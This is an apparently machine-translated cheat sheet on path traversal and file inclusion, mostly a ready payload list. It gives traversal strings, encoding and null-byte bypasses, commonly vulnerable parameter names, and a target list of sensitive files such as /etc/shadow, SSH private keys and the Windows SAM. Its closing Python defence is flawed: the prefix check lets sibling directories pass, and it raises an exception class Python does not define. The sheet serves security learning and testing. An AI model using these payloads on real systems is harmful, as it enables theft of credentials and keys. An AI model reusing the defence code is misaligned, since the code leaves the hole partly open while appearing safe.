# Web Security – Path Traversal and File Inclusion

> Source: WooYun Vulnerability Database | extracted from web-file-infra.md

II. File Traversal and File Inclusion

### 2.1 The Nature of the Vulnerability

```
User input space-> [Trust boundary failure] -> File system space
core: The developer believes that"User input = file name", The attacker exploited"User input = path command"
```

### 2.2 Vulnerability Parameter Identification

Most frequently occurring parameter names (by frequency of occurrence):

```
File-related fields: filename, filepath, path, file, filePath, hdfile, inputFile
Download-related terms: download, down, attachment, attach, doc
Reading methods: read, load, get, fetch, open, input
Template types: template, tpl, page, include, temp
General categories: url, src, dir, folder, resource, name
```

High-risk functional points (TOP 5):
1. File download interface (27 times) - `down.php, download.jsp`
2. Document preview feature (17 times) - `view.php, preview.jsp`
3. Attachment Management (6 times) - `attachment.php`
4. Image loading (5 times) - `pic.php, image.jsp`
5. Log Viewing (4 times) - `log.php, viewlog.jsp`

### 2.3 Directory Traversal Payload

Basic traversal:

```bash
../                          # Linuxstandard
..\..\                       # Windows Standards
../../../../../../../etc/passwd
..\..\..\..\..\..\windows\win.ini
```

Encoding bypass:

```bash
# Single-instance URL encoding
%2e%2e%2f  |  %2e%2e%5c  |  ..%2f  |  %2e%2e/

# URL double encoding
%252e%252e%252f  |  ..%252f

# Extremely long Unicode/UTF-8 encoding (specific to GlassFish)
%c0%ae%c0%ae/%c0%af

# hybrid encoding
..%2f  |  %2e%2e/  |  ..%c0%af
```

Special bypass:

```bash
# Empty-byte truncation (PHP <5.3.4 / older versions of Java)
../../../etc/passwd%00.jpg

# Question mark truncation
../../../WEB-INF/web.xml%3f

# Path obfuscation
....//  |  ....\/  |  ..\/  |  ./../../

# Absolute path/protocol bypass
/etc/passwd
file:///etc/passwd
file://localhost/etc/passwd
```

### 2.4 Quick Reference Table of Sensitive File Paths

Linuxsystem:

```bash
/etc/passwd                    # User List (preferred method of verification)
/etc/shadow                    # Password hash
/etc/hosts                     # Host mapping
/root/.ssh/id_rsa              # SSHprivate key
/root/.bash_history            # Command history
/proc/self/environ             # Process environment variables
/etc/nginx/nginx.conf          # Nginxconfigure
/etc/my.cnf                    # MySQLconfigure
```

Windows system:

```bash
C:\windows\win.ini             # System Configuration (preferred method for verification)
C:\boot.ini                    # Startup Configuration (XP/2003)
C:\inetpub\wwwroot\web.config  # IIS Application Configuration
C:\windows\system32\config\sam # SAMdata base
```

Java Web:

```bash
WEB-INF/web.xml                         # Core configuration (recommended for verification)
WEB-INF/classes/jdbc.properties          # Database Configuration
WEB-INF/classes/applicationContext.xml   # Springconfigure
WEB-INF/classes/hibernate.cfg.xml        # Hibernate Configuration
```

PHPapply:

```bash
config.php | config.inc.php | db.php | conn.php    # General Configuration
wp-config.php                           # WordPress
config_global.php | config_ucenter.php  # Discuz
application/config/database.php         # CodeIgniter
```

ASP.NET:

```bash
web.config                 # Core configuration (including connection strings)
../web.config              # Parent Directory Configuration
```

### 2.5 Defensive Measures

```python
import os
def safe_file_access(user_input, base_dir):
    # 1. Path standardization
    full_path = os.path.normpath(os.path.join(base_dir, user_input))
    # 2. Verification within the permitted directory
    if not full_path.startswith(os.path.normpath(base_dir)):
        raise SecurityError("Path traversal detected")
    # 3. Whitelist extensions
    # 4. Verify that the document exists.
    return full_path
```

Key principles: Path normalization (realpath/normpath) → directory boundary validation → whitelist verification → operation with minimum privileges

---

